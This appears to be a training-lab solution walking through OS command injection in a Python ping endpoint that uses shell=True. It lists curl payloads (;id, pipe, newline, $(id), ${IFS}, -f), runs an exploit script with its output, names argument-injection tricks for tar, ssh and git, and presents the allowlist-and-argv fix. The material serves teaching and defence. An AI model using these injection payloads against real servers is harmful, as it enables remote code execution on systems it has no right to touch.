# Solution — Lab 07.2 OS command injection in a "ping" endpoint

> **Spoiler warning.** This is the complete answer. Try the hints in [LAB.md](LAB.md) first.
> **Time to follow along:** 20–30 min · **Where to run it:** any Linux/macOS shell with Python 3 and `curl` (stdlib only).
> All commands are run from the lab directory unless stated otherwise:
> `modules/07-injection/labs/command-injection-ping`
>
> The outputs below were captured in the lab container, which runs as **root** and does **not** have `ping` installed. On your machine you'll see your own user in `uid=...`, and if `ping` exists you'll also see real ping output. Neither changes the lesson.

---

## 1. The bug in one paragraph

`vulnerable/server.py` lines 33–34 build a command *string* with an f-string, `f"ping -c 1 -W 1 {host}"`, and run it with `subprocess.run(cmd, shell=True)`. `shell=True` means Python executes `/bin/sh -c "<that string>"`, so the **shell** parses the user-controlled `host` value. Every shell metacharacter in it (`;`, `|`, `||`, `&&`, newline, `$( )`, backticks, `${IFS}`, redirections) becomes shell syntax instead of data. Sending `host=127.0.0.1;id` runs `id` on the server as the web server user. The server even echoes stdout/stderr back (line 35), so you see the result directly.

## 2. Background you need

Read [Module 07 README, §1 Mental model and §4 OS command injection and argument injection](../../README.md#4-os-command-injection-and-argument-injection).

The core idea of all injection: **one string carries both code and data**, and an interpreter decides where one ends and the other begins. Here the interpreter is `/bin/sh`.

```
   HTTP: GET /ping?host=127.0.0.1%3Bid
                 │  parse_qs decodes %3B → ';'
                 ▼
   host = "127.0.0.1;id"
                 │  f-string
                 ▼
   cmd  = "ping -c 1 -W 1 127.0.0.1;id"
                 │  subprocess.run(cmd, shell=True)
                 ▼
   execve("/bin/sh", ["sh", "-c", "ping -c 1 -W 1 127.0.0.1;id"])
                 │  the SHELL tokenises it:
                 ▼
     command 1: ping -c 1 -W 1 127.0.0.1
     ;          (sequence operator)
     command 2: id                     ← attacker's code
```

Versus the safe way, with no shell:
```
   execve("/usr/bin/ping", ["ping","-c","1","-W","1","--","127.0.0.1;id"])
                                                       └─ one opaque argv string;
                                                          ping says "unknown host"
```

## 3. Step-by-step walkthrough

### Step 1 — Start the vulnerable server

```bash
# dir: modules/07-injection/labs/command-injection-ping
python3 vulnerable/server.py 19072 &
echo $!          # PID, for kill later
```

### Step 2 — A normal request

```bash
curl -s "localhost:19072/ping?host=127.0.0.1"
```
Real output (container without ping):
```
$ ping -c 1 -W 1 127.0.0.1
/bin/sh: 1: ping: not found
```

**What it means:** the first line is the command string the server built. The second line is the giveaway answer to LAB.md Step 1, *"which process actually parses `host`?"*: the error comes from **`/bin/sh`**, not from Python. A shell is in the loop.

### Step 3 — Sequence with `;`

In URLs, `;` should be encoded as `%3B` (spaces as `%20`). Quote the URL so your own shell doesn't interpret `;` either.

```bash
curl -s "localhost:19072/ping?host=127.0.0.1%3Bid"
```
```
$ ping -c 1 -W 1 127.0.0.1;id
uid=0(root) gid=0(root) groups=0(root)
/bin/sh: 1: ping: not found
```

**What it means:** `id` ran on the server. That's remote code execution. (`uid=0(root)` because the lab container runs as root; a real web server running as root would make this a full system compromise.)

### Step 4 — Two more metacharacters: pipe and newline

```bash
curl -s "localhost:19072/ping?host=127.0.0.1%20%7C%20id"       # "127.0.0.1 | id"
curl -s "localhost:19072/ping?host=127.0.0.1%0aid"             # newline between
```
```
$ ping -c 1 -W 1 127.0.0.1 | id
uid=0(root) gid=0(root) groups=0(root)
/bin/sh: 1: ping: not found
```
```
$ ping -c 1 -W 1 127.0.0.1
id
uid=0(root) gid=0(root) groups=0(root)
/bin/sh: 1: ping: not found
```

- `|` pipes ping's stdout into `id`. `id` ignores stdin and prints anyway.
- `%0a` is a newline. To `sh`, newline is a command separator just like `;`. Many naive filters forget it.

That's three metacharacters, which is what LAB.md Step 2 asks for.

### Step 5 — Why `&&`, `||`, `$(id)` behave differently

```bash
curl -s "localhost:19072/ping?host=127.0.0.1%20%26%26%20id"     # "127.0.0.1 && id"
curl -s "localhost:19072/ping?host=nonexistent%20%7C%7C%20id"   # "nonexistent || id"
```
```
$ ping -c 1 -W 1 127.0.0.1 && id
/bin/sh: 1: ping: not found
```
```
$ ping -c 1 -W 1 nonexistent || id
uid=0(root) gid=0(root) groups=0(root)
/bin/sh: 1: ping: not found
```

- `A && B` runs B only if A **succeeds** (exit 0). Here `ping` doesn't exist (exit 127), so `id` never runs. On a machine *with* ping, `127.0.0.1 && id` works.
- `A || B` runs B only if A **fails**. With no ping, or with a bogus host, `id` runs.

Now substitution:
```bash
curl -s "localhost:19072/ping?host=%24(id)"        # "$(id)"
curl -s "localhost:19072/ping?host=%60id%60"       # "`id`"
```
```
$ ping -c 1 -W 1 $(id)
/bin/sh: 1: ping: not found
```
```
$ ping -c 1 -W 1 `id`
/bin/sh: 1: ping: not found
```

`$(id)` *did* run: the shell executed `id` and pasted its output into ping's argument list. You don't see it because the output went into ping's argv, and ping isn't there to complain about it. With ping installed you'd see something like `ping: uid=0(root): Name or service not known`, which leaks the output via the error message (LAB.md Hint 2).

Prove it ran with a **timing** side channel:
```bash
time curl -s "localhost:19072/ping?host=%24(sleep%202)"
```
```
$ ping -c 1 -W 1 $(sleep 2)
/bin/sh: 1: ping: not found

real	0m2.011s
user	0m0.003s
sys	0m0.003s
```
Two seconds: `sleep 2` ran on the server. This is how you confirm a *blind* injection.

### Step 6 — Space filter bypass with `${IFS}`

```bash
curl -s "localhost:19072/ping?host=127.0.0.1%3Becho%24%7BIFS%7Dpwned"   # "127.0.0.1;echo${IFS}pwned"
```
```
$ ping -c 1 -W 1 127.0.0.1;echo${IFS}pwned
pwned
/bin/sh: 1: ping: not found
```
`$IFS` (Internal Field Separator) expands to whitespace. A blocklist that strips spaces doesn't help.

### Step 7 — Argument injection (LAB.md Step 3)

```bash
curl -s "localhost:19072/ping?host=-f"
```
```
$ ping -c 1 -W 1 -f
/bin/sh: 1: ping: not found
```
No ping here, but read the command: `-f` lands in ping's argument list **as an option**. With ping present that's flood mode (root only), and `-s 65000` sets a huge packet size. This is *argument injection*, and it works **even without a shell**, because it's the *program* (ping) that interprets a leading `-`. Worse examples: `curl -o /var/www/x.php`, `ssh -oProxyCommand=...`, `git --upload-pack=...`, `tar --checkpoint-action=exec=...` (see README §4.4).

### Step 8 — Run the exploit script

```bash
python3 exploit/exploit.py 19072; echo "exit code: $?"
```
```
[+] '127.0.0.1; id'              -> 200 uid=0(root) gid=0(root) groups=0(root)
[-] '127.0.0.1 && id'            -> 200 /bin/sh: 1: ping: not found
[+] 'nonexistent || id'          -> 200 uid=0(root) gid=0(root) groups=0(root)
[+] '127.0.0.1 | id'             -> 200 uid=0(root) gid=0(root) groups=0(root)
[-] '$(id)'                      -> 200 /bin/sh: 1: ping: not found
[-] '`id`'                       -> 200 /bin/sh: 1: ping: not found
[+] '127.0.0.1\nid'              -> 200 uid=0(root) gid=0(root) groups=0(root)
EXPLOIT SUCCEEDED (4 payloads executed `id`)
exit code: 0
```
The `[-]` lines are exactly the conditional/substitution cases explained in Step 5. On a machine with ping, you'll typically get more `[+]` lines. Then stop the server:
```bash
kill %1
```

### Step 9 — The same attacks against the patched server

```bash
python3 patched/server.py 19072 &
for h in "127.0.0.1" "example.com" "127.0.0.1%3Bid" "%24(id)" "-f" "-s%2065000" "127.0.0.1%0aid"; do
  echo "### host=$h"; curl -si "localhost:19072/ping?host=$h" | sed -n '1p;$p'; echo
done
```
```
### host=127.0.0.1
HTTP/1.0 503 Service Unavailable
ping is not installed on this server
### host=example.com
HTTP/1.0 503 Service Unavailable
ping is not installed on this server
### host=127.0.0.1%3Bid
HTTP/1.0 400 Bad Request
invalid host
### host=%24(id)
HTTP/1.0 400 Bad Request
invalid host
### host=-f
HTTP/1.0 400 Bad Request
invalid host
### host=-s%2065000
HTTP/1.0 400 Bad Request
invalid host
### host=127.0.0.1%0aid
HTTP/1.0 400 Bad Request
invalid host
```
Valid hosts pass validation (503 here only because ping is absent; with ping you'd get 200 and ping output). Everything else is a 400, before any process is started. Leave the server running for §6 or `kill %1`.

## 4. The exploit, explained line by line

```python
PAYLOADS = [
    "127.0.0.1; id",            # sequential
    "127.0.0.1 && id",          # conditional (only if ping succeeds)
    "nonexistent || id",        # conditional (only if ping fails)
    "127.0.0.1 | id",           # pipe
    "$(id)",                    # command substitution
    "`id`",                     # legacy substitution
    "127.0.0.1\nid",            # newline is a command separator in sh
]
```
One payload per shell operator family. Using several makes the exploit robust whether or not ping exists or succeeds.

```python
url = f"http://127.0.0.1:{port}/ping?" + urllib.parse.urlencode({"host": host})
```
`urlencode` does the `%3B`/`%20`/`%0A` encoding for you, so the server's `parse_qs` decodes back to exactly the payload string.

```python
hit = "uid=" in out
```
Success criterion: output of `id` came back. That proves *arbitrary* command execution, not just "the server errored".

```python
if "--legit" in sys.argv:
    st_ok, _ = ping(port, "127.0.0.1")
    st_bad, _ = ping(port, "-f")          # argument injection attempt must be refused
    ok = st_ok in (200, 503) and st_bad == 400
```
The functional check: a patch must still accept a valid host (200, or 503 if ping is missing) and must reject the argument-injection value `-f` with a 400. A patch that just removed `shell=True` would fail this, because `-f` would reach ping.

## 5. The fix, explained

Key diff of the handler (`diff -u vulnerable/server.py patched/server.py`):

```diff
+HOSTNAME_RE = re.compile(r"^(?=.{1,253}$)(?!-)[A-Za-z0-9-]{1,63}(?<!-)(\.(?!-)[A-Za-z0-9-]{1,63}(?<!-))*$")
+
+def valid_target(host: str) -> bool:
+    try:
+        ipaddress.ip_address(host)
+        return True
+    except ValueError:
+        return bool(HOSTNAME_RE.fullmatch(host))
 ...
         host = parse_qs(u.query).get("host", [""])[0]
-        # BUG: shell=True + string interpolation = OS command injection.
-        cmd = f"ping -c 1 -W 1 {host}"
-        p = subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=10)
-        self.send(200, f"$ {cmd}\n{p.stdout}{p.stderr}")
+        if not valid_target(host):
+            return self.send(400, "invalid host")
+        ping = shutil.which("ping")
+        if not ping:
+            return self.send(503, "ping is not installed on this server")
+        argv = [ping, "-c", "1", "-W", "1", "--", host]
+        try:
+            p = subprocess.run(argv, shell=False, capture_output=True, text=True, timeout=10)
+        except subprocess.TimeoutExpired:
+            return self.send(504, "timeout")
+        self.send(200, p.stdout + p.stderr)
```

| Change | What it closes |
|---|---|
| **argv list + `shell=False`** | The big one. Python calls `execve()` directly; `host` is one element of argv. No shell exists to interpret `;`, `|`, `$( )`. Closes *command* injection even with no validation. |
| **`valid_target()`**: `ipaddress.ip_address()` or a strict RFC 1123 hostname regex | Allowlist validation: only digits, letters, `-`, `.` (or a valid IPv4/IPv6). The regex forbids a label starting or ending with `-`, so `-f` is rejected. Closes *argument* injection, and gives a clear 400. |
| **`--` before `host`** | POSIX "end of options": even if validation had a bug, ping would treat what follows as an operand, not an option. A second, independent guard against argument injection. |
| `shutil.which("ping")` + 503 | Absolute path (no `PATH` surprises) and a clean error when the tool is missing. |
| `timeout` + 504 | A slow host can't hang a worker forever. |
| No more `$ {cmd}` echo | Don't reflect internal command lines back to users. |

You can see the argv-vs-shell difference in isolation, using `echo` in place of ping:
```bash
python3 -c '
import subprocess
h="127.0.0.1; id"
print(subprocess.run(f"echo ping {h}", shell=True, capture_output=True, text=True).stdout)
print(subprocess.run(["echo","ping","--",h], capture_output=True, text=True).stdout)'
```
```
ping 127.0.0.1
uid=0(root) gid=0(root) groups=0(root)

ping -- 127.0.0.1; id
```
With a shell, `id` ran. Without, `; id` is just text inside one argument.

And the validator on edge cases:
```bash
cd patched && python3 -c '
from server import valid_target
for h in ["127.0.0.1","::1","example.com","-f","a..b","x"*64+".com","bad_host","127.0.0.1 "]: print(repr(h), valid_target(h))'
cd ..
```
```
'127.0.0.1' True
'::1' True
'example.com' True
'-f' False
'a..b' False
'xxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx.com' False
'bad_host' False
'127.0.0.1 ' False
```

**What it still does NOT cover:**
- **Programs that interpret their arguments as code or paths.** argv lists don't help if you call `find` with a user `-exec`, `tar --checkpoint-action`, `git --upload-pack`, ImageMagick delegates, etc. Allowlist values and use `--` (or `--end-of-options` for git).
- **SSRF-ish abuse.** A valid hostname can still be an internal host (`ping internal-db`), useful for network mapping. Restrict targets if that matters.
- **The best fix is not to shell out at all**: use a library (`icmplib`, raw sockets) or a dedicated service with its own sandbox.
- Defence in depth on the host: run the web server as an unprivileged user, and use seccomp/AppArmor to forbid `execve` for web workers that don't need it.

## 6. Verify

```bash
# dir: modules/07-injection/labs/command-injection-ping   (stop any server on 19072 first)
bash test.sh; echo "exit code: $?"
```
Real output:
```
== exploit vs vulnerable ==
[+] '127.0.0.1; id'              -> 200 uid=0(root) gid=0(root) groups=0(root)
[-] '127.0.0.1 && id'            -> 200 /bin/sh: 1: ping: not found
[+] 'nonexistent || id'          -> 200 uid=0(root) gid=0(root) groups=0(root)
[+] '127.0.0.1 | id'             -> 200 uid=0(root) gid=0(root) groups=0(root)
[-] '$(id)'                      -> 200 /bin/sh: 1: ping: not found
[-] '`id`'                       -> 200 /bin/sh: 1: ping: not found
[+] '127.0.0.1\nid'              -> 200 uid=0(root) gid=0(root) groups=0(root)
EXPLOIT SUCCEEDED (4 payloads executed `id`)
== exploit vs patched ==
[-] '127.0.0.1; id'              -> 400 invalid host
[-] '127.0.0.1 && id'            -> 400 invalid host
[-] 'nonexistent || id'          -> 400 invalid host
[-] '127.0.0.1 | id'             -> 400 invalid host
[-] '$(id)'                      -> 400 invalid host
[-] '`id`'                       -> 400 invalid host
[-] '127.0.0.1\nid'              -> 400 invalid host
EXPLOIT FAILED
== functional check vs patched ==
valid host -> 503 (503 = ping binary absent, still correct); '-f' -> 400
PASS: exploit succeeds on vulnerable, fails on patched
exit code: 0
```
`test.sh` also checks that each run reached a real verdict line (not a Python traceback).

## 7. If you're stuck / common mistakes

| Symptom | Cause | Fix |
|---|---|---|
| Your shell runs `id` locally instead of sending it | Unquoted `;` in the curl URL | Quote the URL and encode: `"localhost:19072/ping?host=127.0.0.1%3Bid"` |
| `$(id)` runs on *your* machine | Your shell expands `$(...)` inside double quotes | Encode as `%24(id)`, or use single quotes |
| `&&` payload never shows `uid=` | `ping` is missing or failed, so `&&` short-circuits | Use `;`, `\|`, `\|\|` or newline; or install ping |
| `curl: (3) URL rejected: Malformed input` | Raw space or newline in the URL | Use `%20` and `%0a` |
| `Address already in use` | Previous server still on 19072 | `kill %1` or `pkill -f "server.py 19072"` |
| Your patch removes `shell=True` but `test.sh` functional check fails | `-f` still reaches ping (argument injection) | Add validation that rejects a leading `-`, and put `--` before the value |
| Your patch blocklists `;` and `\|` and the exploit still wins | Newline, `$( )`, backticks, `${IFS}` remain | Don't blocklist; use argv + allowlist |

## 8. Check your understanding

1. Which process interprets the `;` in `host=127.0.0.1;id`, and how did you tell from the output?
   <details><summary>Answer</summary><code>/bin/sh</code>, started by <code>subprocess.run(..., shell=True)</code>. The error <code>/bin/sh: 1: ping: not found</code> shows the shell was running the command line.</details>

2. Why did `$(id)` show no `uid=` output, and how can you prove it still executed?
   <details><summary>Answer</summary>Command substitution put <code>id</code>'s output into ping's arguments, not onto stdout, and ping wasn't there to echo it in an error. Use a side channel: <code>$(sleep 2)</code> makes the response 2 s slower, or write to a file you can read later.</details>

3. If you only change the code to `subprocess.run(["ping","-c","1","-W","1",host])`, what attack remains?
   <details><summary>Answer</summary>Argument injection: <code>host=-f</code> or <code>-s 65000</code> is parsed by ping as an option. Command injection is gone, but you still need validation (no leading <code>-</code>) and/or <code>--</code>.</details>

4. Why is an allowlist regex better than a blocklist of characters like `;`, `|`, `&`, `$` and backticks?
   <details><summary>Answer</summary>Shell grammar is large: newlines, <code>${IFS}</code>, braces, globbing, redirections, and encodings all bypass blocklists. An allowlist describes the small set of valid values (hostname characters), so anything new or unexpected is rejected by default.</details>

5. Name a program where even an argv list plus `--` might not make a user-supplied argument safe.
   <details><summary>Answer</summary>Examples: <code>find</code> (if the user controls expressions like <code>-exec</code>), <code>tar</code> (<code>--checkpoint-action</code> via wildcard filenames), <code>git</code> (<code>--upload-pack</code>, or a URL like <code>ext::sh -c ...</code>), ImageMagick (delegates triggered by file content). The program itself interprets the data as code, so you must allowlist values or avoid the tool.</details>
